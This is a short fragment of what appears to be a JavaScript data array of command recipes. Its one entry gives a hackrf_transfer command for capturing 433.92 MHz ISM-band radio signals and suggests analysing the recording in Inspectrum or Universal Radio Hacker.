        title: 'Capture 433.92 MHz ISM Signal',
        cmd: 'hackrf_transfer -r capture_433.iq -f 433920000 -s 2000000 -l 32 -g 24',
        note: 'Analyze captured I/Q bursts in Inspectrum or Universal Radio Hacker.',
      },
    ],
  },
];
